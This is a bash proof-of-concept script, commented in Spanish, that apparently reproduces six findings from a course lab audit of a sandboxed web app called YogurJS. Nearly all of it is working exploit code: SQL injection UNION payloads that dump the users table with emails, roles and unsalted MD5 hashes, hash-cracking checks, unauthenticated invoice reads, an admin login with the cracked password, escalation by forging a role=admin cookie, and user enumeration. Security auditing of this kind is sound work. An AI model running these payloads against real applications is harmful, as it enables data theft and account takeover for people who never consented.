#!/usr/bin/env bash
# =============================================================================
#  PoC consolidado — Auditoría caja negra YogurJS (ITI-922, UTN)
#  Entorno de laboratorio autorizado. Solo lectura; no realiza escrituras
#  destructivas. Reproduce los 6 hallazgos principales.
# =============================================================================
set -u
B="https://yogurjs.iti922.tusandbox.com"
C="curl -sk --max-time 12"
line(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

line "VULN-06 (A02) Information disclosure: la API refleja la consulta SQL cruda"
$C "$B/api/products?q=Web" | head -c 300; echo

line "VULN-01 (A05) SQL Injection — version, BD y usuario de PostgreSQL"
$C -G "$B/api/products" --data-urlencode \
 "q=zzz%' UNION SELECT 1, version()||' | db='||current_database()||' | user='||current_user, NULL,NULL,NULL -- -" \
 | grep -oE '"name":"PostgreSQL[^"]*"'

line "VULN-01 (A05) SQLi — volcado de la tabla users (credenciales + roles)"
$C -G "$B/api/products" --data-urlencode \
 "q=zzz%' UNION SELECT 99, name||' <'||email||'> role='||role||' :: '||password_hash, NULL,NULL,NULL FROM users -- -" \
 | grep -oE '"name":"[^"]*<[^"]*"'

line "VULN-04 (A04) Hashes MD5 sin sal — crackeo trivial"
for h in 21232f297a57a5a743894a0e4a801fc3:admin 5f4dcc3b5aa765d61d8327deb882cf99:password 4b2a1529867b8d697685b1722ccd0149:viewer; do
  echo "  $(printf '%s' "${h##*:}" | md5sum | cut -d' ' -f1) == ${h%%:*}  (clave: ${h##*:})"
done

line "VULN-03 (A01) IDOR — lectura de facturas SIN autenticación"
for i in 1 2 3 4 5; do
  echo "  factura $i: $($C "$B/api/invoices/$i" | grep -oE '"client_name":"[^"]*"|"total":[0-9.]+' | tr '\n' ' ')"
done

line "Toma de control: login como admin (clave crackeada)"
$C "$B/api/login" -X POST -H 'Content-Type: application/json' \
 -d '{"email":"admin@yogur.test","password":"admin"}' -c /tmp/poc_admin.txt \
 | grep -oE '"role":"[^"]*"|"password_hash":"[^"]*"'
echo "  VULN-05 (A07): fíjese que la respuesta de /api/login incluye password_hash"

line "VULN-02 (A01) Escalada de privilegios: sesión de VIEWER + cookie role=admin"
$C "$B/api/login" -X POST -H 'Content-Type: application/json' \
 -d '{"email":"viewer@yogur.test","password":"viewer"}' -c /tmp/poc_viewer.txt >/dev/null
VTOK=$(grep session /tmp/poc_viewer.txt | awk '{print $7}')
echo -n "  viewer + role=viewer -> /users : "; $C -o /dev/null -w '%{http_code}\n' "$B/users" -b "session=$VTOK; role=viewer"
echo -n "  viewer + role=admin  -> /users : "; $C -o /dev/null -w '%{http_code} (200 = ADMIN)\n' "$B/users" -b "session=$VTOK; role=admin"

line "VULN-05 (A07) Enumeración de usuarios en /api/login"
echo -n "  usuario inexistente: "; $C "$B/api/login" -X POST -H 'Content-Type: application/json' -d '{"email":"nadie@x.com","password":"x"}'
echo; echo -n "  usuario válido:      "; $C "$B/api/login" -X POST -H 'Content-Type: application/json' -d '{"email":"admin@yogur.test","password":"malpass"}'
echo
